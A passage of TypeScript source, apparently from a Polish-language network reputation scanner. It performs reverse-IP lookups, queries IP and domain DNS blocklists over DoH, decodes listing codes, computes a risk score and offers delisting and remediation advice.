    { k: "Hostname", v: d.hostname || "—" }, { k: "Firma", v: d.company || "—" },
    { k: "ASN", v: d.asn || "—" },
    { k: "Kraj / region", v: [d.country, d.region].filter(Boolean).join(", ") || "—" },
    { k: "Miasto", v: d.city || "—" }, { k: "Strefa czasowa", v: d.timezone || "—" },
    { k: "Bogon / prywatny", v: String(d.is_bogon ?? "—") },
  ]});
}
async function addReverseIpIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const txt = await getText(`https://api.hackertarget.com/reverseiplookup/?q=${encodeURIComponent(ip)}`);
  if (!txt) return;
  const clean = txt.trim();
  if (!clean || /error|api count exceeded|invalid/i.test(clean.slice(0, 120))) return;
  const domains = uniq(clean.split(/\r?\n/).map((s: string) => s.trim()).filter(Boolean));
  facts.reverseIpCount = domains.length;
  const shown = domains.slice(0, 60);
  out.push({ title: "🌐 HackerTarget — reverse IP", rows: [
    { k: "Domeny na IP", v: String(domains.length) },
    { k: "Lista", v: shown.join(", ") + (domains.length > shown.length ? ` … (+${domains.length - shown.length})` : "") },
  ]});
}
type DnsblZone = {
  zone: string;
  name: string;
  category: string;
  severity: "critical" | "high" | "medium" | "low";
  removal?: string;
};
const DNSBL_IP_ZONES: DnsblZone[] = [
  { zone: "zen.spamhaus.org", name: "Spamhaus ZEN", category: "spam / exploit / polityka", severity: "critical", removal: "https://check.spamhaus.org/listed/" },
  { zone: "bl.spamcop.net", name: "SpamCop", category: "zgłoszenia spamu", severity: "high", removal: "https://www.spamcop.net/bl.shtml" },
  { zone: "b.barracudacentral.org", name: "Barracuda", category: "reputacja poczty", severity: "high", removal: "https://www.barracudacentral.org/rbl/removal-request" },
  { zone: "dnsbl-1.uceprotect.net", name: "UCEPROTECT L1", category: "pojedynczy adres / spam", severity: "medium", removal: "https://www.uceprotect.net/en/rblcheck.php" },
  { zone: "psbl.surriel.com", name: "PSBL", category: "spam / botnet", severity: "medium", removal: "https://psbl.org/remove" },
  { zone: "all.s5h.net", name: "S5H", category: "spam / nadużycia", severity: "low" },
  { zone: "dnsbl.dronebl.org", name: "DroneBL", category: "otwarte proxy / botnet / brute force", severity: "high", removal: "https://dronebl.org/lookup" },
  { zone: "rbl.efnetrbl.org", name: "EFnet RBL", category: "proxy / IRC / nadużycia", severity: "medium", removal: "https://rbl.efnetrbl.org/" },
  { zone: "bl.mailspike.net", name: "Mailspike", category: "reputacja poczty", severity: "medium", removal: "https://mailspike.org/removal.html" },
  { zone: "ips.backscatterer.org", name: "Backscatterer", category: "backscatter / błędne odbicia", severity: "low", removal: "https://www.backscatterer.org/?target=removal" },
  { zone: "dnsbl.spfbl.net", name: "SPFBL", category: "SPF / reputacja poczty", severity: "medium", removal: "https://spfbl.net/en/removal/" },
  { zone: "ubl.lashback.com", name: "Lashback UBL", category: "wypisana poczta masowa", severity: "low" },
  { zone: "bl.blocklist.de", name: "Blocklist.de", category: "ataki / brute force / spam", severity: "high", removal: "https://www.blocklist.de/en/requestremove.html" },
  { zone: "rbl.interserver.net", name: "InterServer RBL", category: "spam / nadużycia", severity: "medium" },
  { zone: "dnsbl.justspam.org", name: "JustSpam", category: "spam / reputacja poczty", severity: "low" },
  { zone: "bl.nordspam.com", name: "NordSpam BL", category: "spam / reputacja", severity: "low" },
  { zone: "rbl.abuse.ro", name: "Abuse.ro RBL", category: "nadużycia / spam", severity: "medium", removal: "https://rbl.abuse.ro/" },
];
const DNSBL_DOMAIN_ZONES: DnsblZone[] = [
  { zone: "dbl.spamhaus.org", name: "Spamhaus DBL", category: "spam / phishing / malware / botnet", severity: "critical", removal: "https://www.spamhaus.org/domain-reputation/" },
  { zone: "multi.surbl.org", name: "SURBL", category: "spam / phishing / malware / zhackowana strona", severity: "high", removal: "https://www.surbl.org/surbl-analysis" },
  { zone: "black.uribl.com", name: "URIBL", category: "URI w treści spamu", severity: "high" },
  { zone: "dbl.spameatingmonkey.net", name: "SpamEatingMonkey DBL", category: "reputacja domeny", severity: "medium", removal: "https://www.spameatingmonkey.net/remove" },
  { zone: "uribl.spameatingmonkey.net", name: "SpamEatingMonkey URIBL", category: "URI w treści spamu", severity: "medium", removal: "https://www.spameatingmonkey.net/remove" },
  { zone: "dnsbl.spamrats.com", name: "SpamRats DBL", category: "spam / reputacja domeny", severity: "medium", removal: "https://www.spamrats.com/removal.php" },
  { zone: "rhsbl.ryms.net", name: "RYMS RHSBL", category: "reputacja domeny / poczta", severity: "low", removal: "http://ryms.net/?page=removal" },
  { zone: "dbl.nordspam.com", name: "NordSpam DBL", category: "reputacja domeny", severity: "low" },
];
const DNSBL_SEVERITY_WEIGHT: Record<DnsblZone["severity"], number> = { critical: 30, high: 20, medium: 10, low: 5 };
type DnsblResult = { state: "listed" | "clear" | "unavailable"; codes: string[]; details: string[]; resolver?: string; ttl?: number; response?: string; reason?: string };
function dnsblCodeMeaning(zone: string, code: string): string {
  if (zone === "zen.spamhaus.org") {
    const meanings: Record<string, string> = {
      "127.0.0.2": "SBL — źródło spamu / operacja spamowa", "127.0.0.3": "CSS — automatycznie wykryte źródło spamu",
      "127.0.0.4": "XBL — adres powiązany z nadużyciem lub przejętym hostem", "127.0.0.9": "DROP — adres w zakresie oznaczonym przez Spamhaus",
      "127.0.0.10": "PBL — zakres, z którego nie powinno się wysyłać poczty bezpośrednio", "127.0.0.11": "PBL — zakres, z którego nie powinno się wysyłać poczty bezpośrednio",
      "127.0.0.30": "BCL — lista reputacyjna botnetów", "127.255.255.252": "błędna nazwa strefy DNSBL",
      "127.255.255.254": "zapytanie przez publiczny resolver DNS jest blokowane", "127.255.255.255": "przekroczony limit zapytań DNSBL",
    };
    return meanings[code] || (/^127\.255\.255\./.test(code) ? "kod błędu Spamhaus — to nie jest wpis reputacyjny" : "wpis Spamhaus; kod nie ma opisu w skanerze");
  }
  if (zone === "dbl.spamhaus.org") {
    const meanings: Record<string, string> = {
      "127.0.1.2": "domena związana ze spamem", "127.0.1.4": "domena związana z phishingiem", "127.0.1.5": "domena związana z malware", "127.0.1.6": "domena botnetu / serwera C&C",
      "127.0.1.102": "nadużyta legalna domena — spam", "127.0.1.103": "nadużyta domena przekierowująca", "127.0.1.104": "nadużyta legalna domena — phishing",
      "127.0.1.105": "nadużyta legalna domena — malware", "127.0.1.106": "nadużyta legalna domena — botnet / C&C", "127.0.1.255": "zapytanie IP jest niedozwolone w DBL",
      "127.255.255.252": "błędna nazwa strefy DNSBL", "127.255.255.254": "zapytanie przez publiczny resolver DNS jest blokowane", "127.255.255.255": "przekroczony limit zapytań DNSBL",
    };
    return meanings[code] || (/^127\.255\.255\./.test(code) ? "kod błędu Spamhaus — to nie jest wpis reputacyjny" : "wpis Spamhaus DBL; sprawdź dokładny kod");
  }
  if (zone === "multi.surbl.org") {
    if (code === "127.0.0.1") return "zapytanie zablokowane przez SURBL — to nie jest wpis domeny";
    const bits = Number(code.split(".")[3]);
    const categories: Array<[number, string]> = [[4, "domena jednorazowej poczty"], [8, "phishing"], [16, "malware"], [32, "śledzenie kliknięć"], [64, "spam / nadużycia"], [128, "zhackowana strona"]];
    const names = categories.filter(([bit]) => (bits & bit) !== 0).map(([, label]) => label);
    return names.length ? names.join(" + ") : "wpis SURBL; nieznany lub zarezerwowany kod bitmaski";
  }
  if (zone === "black.uribl.com") {
    if (code === "127.0.0.1") return "zapytanie URIBL zablokowane lub odrzucone — to nie jest wpis";
    if (code === "127.0.0.2") return "domena na czarnej liście URIBL";
  }
  if (zone === "dnsbl-1.uceprotect.net" && code === "127.0.0.2") return "UCEPROTECT Level 1 — wpis dotyczy tego adresu IP";
  if (zone === "b.barracudacentral.org" && code === "127.0.0.2") return "adres na Barracuda Reputation Block List";
  if (zone === "dnsbl.dronebl.org") {
    const meanings: Record<string, string> = {
      "127.0.0.3": "IRC drone", "127.0.0.5": "bottler", "127.0.0.6": "nieznany spambot", "127.0.0.7": "DDoS drone",
      "127.0.0.8": "otwarty proxy SOCKS", "127.0.0.9": "otwarty proxy HTTP", "127.0.0.10": "łańcuch proxy", "127.0.0.11": "proxy WWW",
      "127.0.0.13": "brute force", "127.0.0.14": "otwarty proxy Wingate", "127.0.0.15": "przejęty router", "127.0.0.16": "robak autorootujący",
      "127.0.0.17": "botnet", "127.0.0.18": "otwarty resolver DNS",
    };
    return meanings[code] || "wpis DroneBL; kod nie ma opisu w skanerze";
  }
  if (zone === "bl.blocklist.de" && code === "127.0.0.2") return "adres zgłoszony za ataki (brute force / spam / exploitation)";
  if (zone === "rbl.interserver.net" && /^127\.0\.0\.\d+$/.test(code)) return "adres na liście InterServer — spam lub nadużycia";
  if (zone === "rbl.abuse.ro") {
    const meanings: Record<string, string> = {
      "127.0.0.2": "adres nadużywany — spam / abuse",
      "127.0.0.3": "adres powiązany z phishingiem lub malware",
      "127.0.0.4": "adres w botnecie / po kompromitacji",
    };
    return meanings[code] || "wpis Abuse.ro RBL; sprawdź kod na stronie listy";
  }
  if (zone === "dnsbl.justspam.org" && code === "127.0.0.2") return "adres zgłoszony jako źródło spamu";
  if (zone === "bl.nordspam.com" && code === "127.0.0.2") return "adres na NordSpam Blocklist";
  if (zone === "dnsbl.spamrats.com" && code === "127.0.0.2") return "domena zgłoszona jako źródło spamu";
  if (zone === "rhsbl.ryms.net" && /^127\.0\.0\.\d+$/.test(code)) return "domena o złej reputacji pocztowej (RYMS RHSBL)";
  if (zone === "dbl.nordspam.com" && code === "127.0.0.2") return "domena na NordSpam Domain Blocklist";
  if (zone === "bl.spamcop.net" && /^127\.0\.0\.2$/.test(code)) return "adres zgłoszony jako źródło spamu (SpamCop)";
  if (zone === "dnsbl-1.uceprotect.net" && /^127\.0\.0\.\d+$/.test(code)) return "UCEPROTECT Level 1 — adres na liście spamu/nadużyć";
  if (zone === "psbl.surriel.com" && code === "127.0.0.2") return "adres na Passive Spam Block List (spam/botnet)";
  if (zone === "all.s5h.net" && /^127\.0\.0\.\d+$/.test(code)) return "adres na liście S5H (spam/nadużycia)";
  if (zone === "rbl.efnetrbl.org") {
    const meanings: Record<string, string> = { "127.0.0.2": "otwarty proxy", "127.0.0.3": "serwer IRC zły/porzucony", "127.0.0.4": "adres wstrzykujący spam do IRC", "127.0.0.5": "otwarty SOCKS/HTTP proxy", "127.0.0.6": "bot/robak IRC", "127.0.0.7": "adres nadużywany w IRC" };
    return meanings[code] || "wpis EFnet RBL";
  }
  if (zone === "bl.mailspike.net" && /^127\.0\.0\.\d+$/.test(code)) return "adres na Mailspike BL (reputacja poczty)";
  if (zone === "ips.backscatterer.org" && /^127\.0\.0\.\d+$/.test(code)) return "adres wysyła backscatter (błędne odbicia poczty)";
  if (zone === "dnsbl.spfbl.net" && /^127\.0\.0\.\d+$/.test(code)) return "adres na SPFBL — reputacja/SPF poczty";
  if (zone === "ubl.lashback.com" && /^127\.0\.0\.\d+$/.test(code)) return "adres na Lashback UBL (wypisana poczta masowa)";
  if (zone === "rbl.interserver.net" && /^127\.0\.0\.\d+$/.test(code)) return "adres na liście InterServer — spam lub nadużycia";
  if (zone === "dnsbl.justspam.org" && /^127\.0\.0\.\d+$/.test(code)) return "adres zgłoszony jako źródło spamu (JustSpam)";
  if (zone === "bl.nordspam.com" && /^127\.0\.0\.\d+$/.test(code)) return "adres na NordSpam Blocklist";
  if (zone === "dbl.spameatingmonkey.net" && /^127\.0\.0\.\d+$/.test(code)) return "domena na SpamEatingMonkey DBL";
  if (zone === "uribl.spameatingmonkey.net" && /^127\.0\.0\.\d+$/.test(code)) return "domena/URI w treści spamu (SpamEatingMonkey URIBL)";
  if (zone === "dnsbl.spamrats.com" && /^127\.0\.0\.\d+$/.test(code)) return "domena zgłoszona w SpamRats";
  if (zone === "rhsbl.ryms.net" && /^127\.0\.0\.\d+$/.test(code)) return "domena o złej reputacji pocztowej (RYMS RHSBL)";
  if (zone === "dbl.nordspam.com" && /^127\.0\.0\.\d+$/.test(code)) return "domena na NordSpam Domain Blocklist";
  if (code === "127.0.0.2") return "adres/domena znajduje się na tej liście";
  if (/^127\.255\.255\./.test(code)) return "specjalny kod błędu DNSBL — nie interpretuj go jako wpisu";
  return "odpowiedź DNSBL; szczegółowe znaczenie kodu nie jest znane";
}
function dnsblClearLabel(zone: string, response?: string): string {
  const reason = response || "brak rekordu";
  if (zone.endsWith("spamhaus.org")) return `✅ Brak rekordu (${reason}) · publiczny resolver może nie ujawnić pełnego wyniku Spamhaus`;
  if (zone === "multi.surbl.org" || zone === "black.uribl.com") return `✅ Brak rekordu (${reason}) · publiczne resolvery mogą być ograniczane przez tę listę`;
  return `✅ Brak wpisu w odpowiedzi (${reason})`;
}
async function checkDnsbl(qname: string, zone: string): Promise<DnsblResult> {
  const d = await doh(qname, "A");
  if (!d) return { state: "unavailable", codes: [], details: [], reason: "brak odpowiedzi od resolverów DoH" };
  const answers: any[] = (Array.isArray(d.Answer) ? d.Answer : []).filter((a: any) => Number(a.type) === 1);
  const codes: string[] = uniq<string>(answers.map((a: any) => String(a.data || "").trim()).filter((code: string) => Boolean(code)));
  const resolver = d._resolver;
  const ttls = answers.map((a: any) => Number(a.TTL)).filter((n: number) => Number.isFinite(n) && n >= 0);
  const ttl = ttls.length ? Math.min(...ttls) : undefined;
  const response = d.Status === 3 ? "NXDOMAIN" : d.Status === 0 ? (codes.length ? "A record" : "NODATA") : `DNS status ${d.Status ?? "unknown"}`;
  const errorCodes: string[] = codes.filter((code: string) => /^127\.255\.255\./.test(code) || (zone === "dbl.spamhaus.org" && code === "127.0.1.255") || ((zone === "multi.surbl.org" || zone === "black.uribl.com") && code === "127.0.0.1"));
  if (errorCodes.length) return { state: "unavailable", codes, details: txtValues(await doh(qname, "TXT")), resolver, ttl, response, reason: uniq(errorCodes.map(code => dnsblCodeMeaning(zone, code))).join("; ") };
  if (codes.length) {
    if (codes.some((code: string) => !/^127\./.test(code))) return { state: "unavailable", codes, details: [], resolver, ttl, response, reason: "odpowiedź zawiera adres poza 127.0.0.0/8; wynik odrzucono jako nieoczekiwany" };
    return { state: "listed", codes, details: txtValues(await doh(qname, "TXT")), resolver, ttl, response };
  }
  if (d.Status === 0 || d.Status === 3) return { state: "clear", codes: [], details: [], resolver, ttl, response };
  return { state: "unavailable", codes: [], details: [], resolver, ttl, response, reason: "resolver DNS nie zwrócił poprawnego wyniku" };
}
type DnsblCheck = { target: string; kind: "IP" | "Domena"; qname: string; zone: string; name: string; meta: DnsblZone; result: DnsblResult };
function dnsblValue(check: DnsblCheck): string {
  const { result: r, zone, name, meta } = { result: check.result, zone: check.zone, name: check.name, meta: check.meta };
  const tag = `${meta.category} · istotność listy: ${meta.severity.toUpperCase()}`;
  const provenance = `\n   Zapytanie: ${check.qname} · strefa: ${zone}${r.resolver ? ` · resolver: ${r.resolver}` : ""}`;
  if (r.state === "listed") {
    const codes = r.codes.map(code => `${code} — ${dnsblCodeMeaning(zone, code)}`).join("\n   ");
    const txt = r.details.length ? `\n   TXT listy: ${r.details.join(" · ")}` : "";
    return `🔴 WPIS na ${name} [${tag}]\n   ${codes}${txt}${r.ttl !== undefined ? `\n   TTL odpowiedzi: ${r.ttl}s` : ""}${provenance}`;
  }
  if (r.state === "unavailable") {
    return `⚠️ NIEROZSTRZYGNIĘTE (${name}) [${tag}]: ${r.reason || "brak poprawnej odpowiedzi"}${r.codes.length ? `\n   kody odpowiedzi: ${r.codes.join(", ")}` : ""}${r.details.length ? `\n   TXT diagnostyczny: ${r.details.join(" · ")}` : ""}${r.ttl !== undefined ? `\n   TTL odpowiedzi: ${r.ttl}s` : ""}${provenance}`;
  }
  return `✅ Brak wpisu (${name}) [${tag}]${r.response ? ` · odpowiedź: ${r.response}` : ""}${r.ttl !== undefined ? ` · TTL ${r.ttl}s` : ""}${provenance}`;
}
async function addDnsblIntel(ip: string, hostname: string | undefined, facts: Facts, out: Card[]): Promise<void> {
  const rows: Row[] = [];
  const checks: DnsblCheck[] = [];
  rows.push({ k: "Sprawdzany cel", v: `${ip}${hostname ? ` · ${hostname}` : ""}` });
  const rejectedZones: string[] = [];
  const evaluateZoneTrust = async (z: DnsblZone, kind: "IP" | "Domena"): Promise<string | null> => {
    const nsResp = await doh(z.zone, "NS").catch(() => null);
    if (!nsResp) return `${z.zone}: brak odpowiedzi NS (strefa niedostępna)`;
    if (Number(nsResp.Status) === 3) return `${z.zone}: strefa nie istnieje (NXDOMAIN) — lista nieaktywna`;
    const controlQ = kind === "IP" ? `7.113.0.203.${z.zone}` : `${randomLabel()}.${z.zone}`; // TEST-NET 203.0.113.7 (odwrócony) — adres dokumentacyjny, nie bywa listowany jako zrodlo spamu/resolver
    const ctrl = await checkDnsbl(controlQ, z.zone);
    if (ctrl.state === "listed") return `${z.zone}: zwraca wpis także dla zapytania kontrolnego (wildcard/martwa lista)`;
    if (ctrl.state === "unavailable") return `${z.zone}: zapytanie kontrolne niedostępne (${ctrl.reason || "brak odpowiedzi"})`;
    return null;
  };
  if (!ip.includes(":")) {
    const octets = ip.split(".").map(Number);
    const valid = octets.length === 4 && octets.every(n => Number.isInteger(n) && n >= 0 && n <= 255);
    const special = valid && (octets[0] === 0 || octets[0] === 10 || octets[0] === 127 || octets[0] >= 224 || (octets[0] === 169 && octets[1] === 254) || (octets[0] === 172 && octets[1] >= 16 && octets[1] <= 31) || (octets[0] === 192 && octets[1] === 168) || (octets[0] === 100 && octets[1] >= 64 && octets[1] <= 127) || (octets[0] === 192 && octets[1] === 0 && octets[2] === 2) || (octets[0] === 198 && (octets[1] === 18 || octets[1] === 19 || (octets[1] === 51 && octets[2] === 100))) || (octets[0] === 203 && octets[1] === 0 && octets[2] === 113));
    if (!valid) rows.push({ k: "IP", v: "⚠️ Nieprawidłowy IPv4 — listy IP nie były sprawdzane." });
    else if (special) rows.push({ k: "IP", v: "ℹ️ Adres prywatny, specjalny lub testowy — reputacja publicznych DNSBL nie ma tu miarodajnego zastosowania." });
    else {
      const reversed = ip.split(".").reverse().join(".");
      const ipTrust = await mapLimit(DNSBL_IP_ZONES, 10, async z => ({ z, reason: await evaluateZoneTrust(z, "IP") }));
      const trustedIpZones = ipTrust.filter(x => !x.reason).map(x => x.z);
      for (const { z, reason } of ipTrust) if (reason) { rejectedZones.push(reason); checks.push({ target: ip, kind: "IP", qname: `${reversed}.${z.zone}`, zone: z.zone, name: z.name, meta: z, result: { state: "unavailable", codes: [], details: [], reason: `Odrzucono strefę przed sprawdzeniem: ${reason}` } }); }
      const results = await mapLimit(trustedIpZones, 10, async z => ({ z, r: await checkDnsbl(`${reversed}.${z.zone}`, z.zone) }));
      for (const { z, r } of results) checks.push({ target: ip, kind: "IP", qname: `${reversed}.${z.zone}`, zone: z.zone, name: z.name, meta: z, result: r });
    }
  } else {
    rows.push({ k: "IP · IPv6", v: "⚪ Publiczne listy IP używane w skanerze są IPv4-only (m.in. Spamhaus ZEN nie obsługuje zapytań IPv6). Brak wyniku nie oznacza, że adres IPv6 jest czysty." });
  }
  if (hostname) {
    const host = hostname.toLowerCase().replace(/\.$/, "");
    const base = baseDomainOf(host);
    const domains = uniq([host, base]);
    const domTrust = await mapLimit(DNSBL_DOMAIN_ZONES, 8, async z => ({ z, reason: await evaluateZoneTrust(z, "Domena") }));
    const trustedDomainZones = domTrust.filter(x => !x.reason).map(x => x.z);
    await Promise.all(domains.map(async domain => {
      const results = await mapLimit(trustedDomainZones, 8, async z => ({ z, r: await checkDnsbl(`${domain}.${z.zone}`, z.zone) }));
      for (const { z, r } of results) checks.push({ target: domain, kind: "Domena", qname: `${domain}.${z.zone}`, zone: z.zone, name: z.name, meta: z, result: r });
    }));
    for (const { z, reason } of domTrust) if (reason) { rejectedZones.push(reason); checks.push({ target: domains[0], kind: "Domena", qname: `${domains[0]}.${z.zone}`, zone: z.zone, name: z.name, meta: z, result: { state: "unavailable", codes: [], details: [], reason: `Odrzucono strefę przed sprawdzeniem: ${reason}` } }); }
  } else rows.push({ k: "Domena", v: "Nie podano domeny — sprawdzono tylko adres IP." });
  const listedChecks = checks.filter(c => c.result.state === "listed");
  const unavailable = checks.filter(c => c.result.state === "unavailable").length;
  const clear = checks.filter(c => c.result.state === "clear").length;
  const listed = uniq(listedChecks.map(c => `${c.kind === "IP" ? "IP" : `domena ${c.target}`}: ${c.name}`));
  facts.dnsblListed = listed;
  facts.dnsblCounts = { listed: listedChecks.length, clear, unavailable, total: checks.length };
  const dnsblScore = Math.min(100, listedChecks.reduce((sum, c) => sum + DNSBL_SEVERITY_WEIGHT[c.meta.severity], 0));
  facts.dnsblScore = dnsblScore;
  if (listed.length) addRisk(facts, `Blacklist×${listed.length}`);
  const sevOrder: Array<DnsblZone["severity"]> = ["critical", "high", "medium", "low"];
  const listedBySev = sevOrder.map(sev => {
    const list = listedChecks.filter(c => c.meta.severity === sev);
    return list.length ? `${sev === "critical" ? "🔴" : sev === "high" ? "🟠" : sev === "medium" ? "🟡" : "⚪"} ${sev.toUpperCase()} (${list.length}): ${list.map(c => c.name).join(", ")}` : "";
  }).filter(Boolean).join("\n");
  rows.unshift({ k: "Podsumowanie", v: `🔴 ${listedChecks.length} wpisów · ✅ ${clear} odpowiedzi bez wpisu · ⚠️ ${unavailable} list niedostępnych lub nierozstrzygniętych · ${checks.length} sprawdzeń${listedChecks.length ? `\nIndeks ryzyka DNSBL: ${dnsblScore}/100` : "\nIndeks ryzyka DNSBL: 0/100"}` });
  if (listedBySev) rows.push({ k: "Wpisy wg istotności", v: listedBySev });
  const catMap = new Map<string, { listed: number; total: number }>();
  for (const c of checks) {
    const key = c.meta.category.split(" / ")[0].split(",")[0].trim();
    const e = catMap.get(key) || { listed: 0, total: 0 };
    e.total++;
    if (c.result.state === "listed") e.listed++;
    catMap.set(key, e);
  }
  const catRows = Array.from(catMap.entries()).sort((a, b) => b[1].listed - a[1].listed || b[1].total - a[1].total)
    .map(([cat, e]) => `${e.listed ? "🔴" : "✅"} ${cat}: ${e.listed}/${e.total}`);
  if (catRows.length) rows.push({ k: "Listy wg kategorii", v: `${catRows.join("\n")}\nKategorie zawierają zarówno listy IP, jak i domenowe; „wpis” oznacza odpowiedź listy, nie potwierdzone nadużycie.` });
  rows.splice(1, 0, { k: "Sprawdzono", v: `${checks.length} zapytań · ${new Intl.DateTimeFormat("pl-PL", { dateStyle: "medium", timeStyle: "short" }).format(new Date())}` });
  if (rejectedZones.length) rows.push({ k: "Weryfikacja stref (kontrola)", v: `Odrzucono ${rejectedZones.length} stref jako niewiarygodne — nie wpływają na wynik:\n${rejectedZones.join("\n")}` });
  if (listed.length) rows.push({ k: "Wpisy — priorytet", v: listed.join("\n") });
  facts.dnsblListedDetails = listedChecks.map(c => ({
    target: c.target, kind: c.kind, name: c.name, zone: c.zone, severity: c.meta.severity,
    codes: c.result.codes.slice(), meanings: c.result.codes.map(code => dnsblCodeMeaning(c.zone, code)),
  }));
  if (listedChecks.length) {
    const meaningLines = listedChecks.map(c => `${c.kind === "IP" ? "IP" : `domena ${c.target}`} · ${c.name} [${c.meta.severity.toUpperCase()}]\n   ${c.result.codes.map(code => `${code} — ${dnsblCodeMeaning(c.zone, code)}`).join("\n   ")}`);
    rows.push({ k: "Wpisy — dekodowanie kodów", v: meaningLines.join("\n") });
  }
  const targetStats = new Map<string, { listed: number; clear: number; unavailable: number; total: number; severity: number }>();
  for (const c of checks) {
    const key = c.kind === "IP" ? "IP" : `domena ${c.target}`;
    const s = targetStats.get(key) || { listed: 0, clear: 0, unavailable: 0, total: 0, severity: 0 };
    s.total++;
    if (c.result.state === "listed") { s.listed++; s.severity = Math.min(100, s.severity + DNSBL_SEVERITY_WEIGHT[c.meta.severity]); }
    else if (c.result.state === "clear") s.clear++;
    else s.unavailable++;
    targetStats.set(key, s);
  }
  if (targetStats.size > 1) {
    rows.push({ k: "Wynik wg celu", v: Array.from(targetStats.entries()).map(([key, s]) => `${key}: 🔴 ${s.listed} wpisów · ✅ ${s.clear} czystych · ⚠️ ${s.unavailable} nierozstrzygniętych · ${s.total} list · indeks ${s.severity}/100`).join("\n") });
  }
  const clearedNames = checks.filter(c => c.result.state === "clear");
  if (clearedNames.length) {
    const byKind = new Map<string, string[]>();
    for (const c of clearedNames) {
      const key = `${c.kind === "IP" ? "IP" : `domena ${c.target}`}`;
      if (!byKind.has(key)) byKind.set(key, []);
      byKind.get(key)!.push(c.name);
    }
    rows.push({ k: "Listy bez wpisu (czyste)", v: Array.from(byKind.entries()).map(([key, names]) => `${key}: ${names.join(", ")}`).join("\n") });
  }
  const unresolved = checks.filter(c => c.result.state === "unavailable");
  if (unresolved.length) {
    rows.push({ k: "Nierozstrzygnięte — przyczyny", v: unresolved.map(c => `${c.kind === "IP" ? "IP" : `domena ${c.target}`} · ${c.name}: ${c.result.reason || "brak poprawnej odpowiedzi"}${c.result.codes.length ? ` (kody: ${c.result.codes.join(", ")})` : ""}`).join("\n") });
  }
  const weightBreakdown = sevOrder.map(sev => {
    const list = listedChecks.filter(c => c.meta.severity === sev);
    return list.length ? `${sev}: ${list.length} × ${DNSBL_SEVERITY_WEIGHT[sev]} pkt = ${Math.min(100, list.length * DNSBL_SEVERITY_WEIGHT[sev])}` : "";
  }).filter(Boolean);
  if (weightBreakdown.length) rows.push({ k: "Indeks DNSBL — rozbicie", v: `${weightBreakdown.join(" · ")} → suma ograniczona do 100: ${dnsblScore}/100` });
  const ttlValues = checks.map(c => c.result.ttl).filter((n): n is number => typeof n === "number" && Number.isFinite(n)).sort((a, b) => a - b);
  if (ttlValues.length) {
    const median = ttlValues[Math.floor(ttlValues.length / 2)];
    rows.push({ k: "TTL odpowiedzi DNSBL", v: `min ${ttlValues[0]}s · mediana ${median}s · max ${ttlValues[ttlValues.length - 1]}s (${ttlValues.length}/${checks.length} odpowiedzi z TTL)\nKrótki TTL oznacza szybką propagację zmian; długi może utrzymywać nieaktualny wynik w cache.` });
  }
  const criticalListed = listedChecks.filter(c => c.meta.severity === "critical");
  if (criticalListed.length) {
    rows.push({ k: "🔴 Wpisy krytyczne — działaj najpierw", v: criticalListed.map(c => `${c.kind === "IP" ? "IP" : `domena ${c.target}`} · ${c.name}: ${c.result.codes.map(code => dnsblCodeMeaning(c.zone, code)).join("; ")}`).join("\n") + "\nWpisy na listach o najwyższej istotności mogą blokować pocztę lub sygnalizować aktywne nadużycie — zweryfikuj i podejmij działania natychmiast." });
  }
  const codeCounts = new Map<string, number>();
  for (const c of listedChecks) for (const code of c.result.codes) codeCounts.set(code, (codeCounts.get(code) || 0) + 1);
  if (codeCounts.size) rows.push({ k: "Kody odpowiedzi — częstość", v: Array.from(codeCounts.entries()).sort((a, b) => b[1] - a[1]).map(([code, n]) => `${code}: ${n}×`).join(" · ") + "\nTen sam kod może występować na wielu listach; nie traktuj liczby wystąpień jako liczby niezależnych incydentów." });
  const advice: string[] = [];
  const listedZones = new Set(listedChecks.map(c => c.zone));
  const listedMeanings = listedChecks.flatMap(c => c.result.codes.map(code => dnsblCodeMeaning(c.zone, code))).join(" ");
  if (listedZones.has("zen.spamhaus.org")) {
    if (/PBL/.test(listedMeanings)) advice.push("Spamhaus PBL (127.0.0.10/11): adres należy do puli, z której nie powinno się wysyłać poczty bezpośrednio — to zwykle konfiguracja ISP/klienta, nie dowód spamu. Sprawdź, czy poczta wychodzi przez relay operatora.");
    if (/SBL|CSS|XBL|BCL|DROP/.test(listedMeanings)) advice.push("Spamhaus SBL/XBL/BCL: poważny sygnał nadużyć lub przejętego hosta — sprawdź logi, oprogramowanie i zabezpiecz usługi pocztowe.");
  }
  if (listedZones.has("dbl.spamhaus.org") || listedZones.has("multi.surbl.org") || listedZones.has("black.uribl.com")) advice.push("Listy domenowe (DBL/SURBL/URIBL): sprawdź, czy domena nie hostuje phishingu/malware lub czy nie została zhakowana; przejrzyj treść strony i formularze, a po naprawie złóż removal.");
  if (listedZones.has("dnsbl.dronebl.org") || listedZones.has("bl.blocklist.de") || listedZones.has("rbl.abuse.ro")) advice.push("Listy nadużyć (DroneBL/Blocklist.de/Abuse.ro): adres był widziany w atakach, brute force lub botnecie — sprawdź, czy host nie jest przejęty, i ogranicz eksponowane usługi (SSH/RDP/poczta).");
  if (listedZones.has("psbl.surriel.com") || listedZones.has("bl.spamcop.net") || listedZones.has("b.barracudacentral.org") || listedZones.has("dnsbl-1.uceprotect.net")) advice.push("Listy spamu (PSBL/SpamCop/Barracuda/UCEPROTECT): zweryfikuj, czy z adresu nie jest wysyłany spam lub czy nie ma otwartego relay; skonfiguruj SPF/DKIM/DMARC i rate limiting.");
  if (listedChecks.some(c => c.kind === "Domena")) advice.push("Wpis domenowy dotyczy reputacji domeny/URI (często w kontekście e-maila) — nie musi oznaczać, że cała witryna jest złośliwa, ale wymaga wyjaśnienia i removal.");
  if (unresolved.length && !listedChecks.length) advice.push("Część list nie odpowiedziała lub zablokowała publiczny resolver — zweryfikuj reputację bezpośrednio u operatorów list (np. przez własny resolver/panel), zanim uznasz adres za czysty.");
  if (listedChecks.length) advice.push("Po usunięciu przyczyny złóż wniosek o delisting u operatorów list z sekcji „Delisting / removal” i odczekaj na propagację TTL.");
  if (!advice.length) advice.push("Brak wpisów w zwróconych odpowiedziach. To wynik chwilowy — listy aktualizują się z opóźnieniem, a publiczne resolvery mogą być blokowane.");
  facts.dnsblAdvice = advice;
  rows.push({ k: "Rekomendacje / dalsze kroki", v: advice.join("\n") });
  {
    const manual = checks.filter(c => c.result.state === "listed").sort((a, b) => sevOrder.indexOf(a.meta.severity) - sevOrder.indexOf(b.meta.severity));
    const sample = (manual.length ? manual : checks).slice(0, 10);
    if (sample.length) {
      const cmdLines = sample.map(c => {
        const q = c.qname;
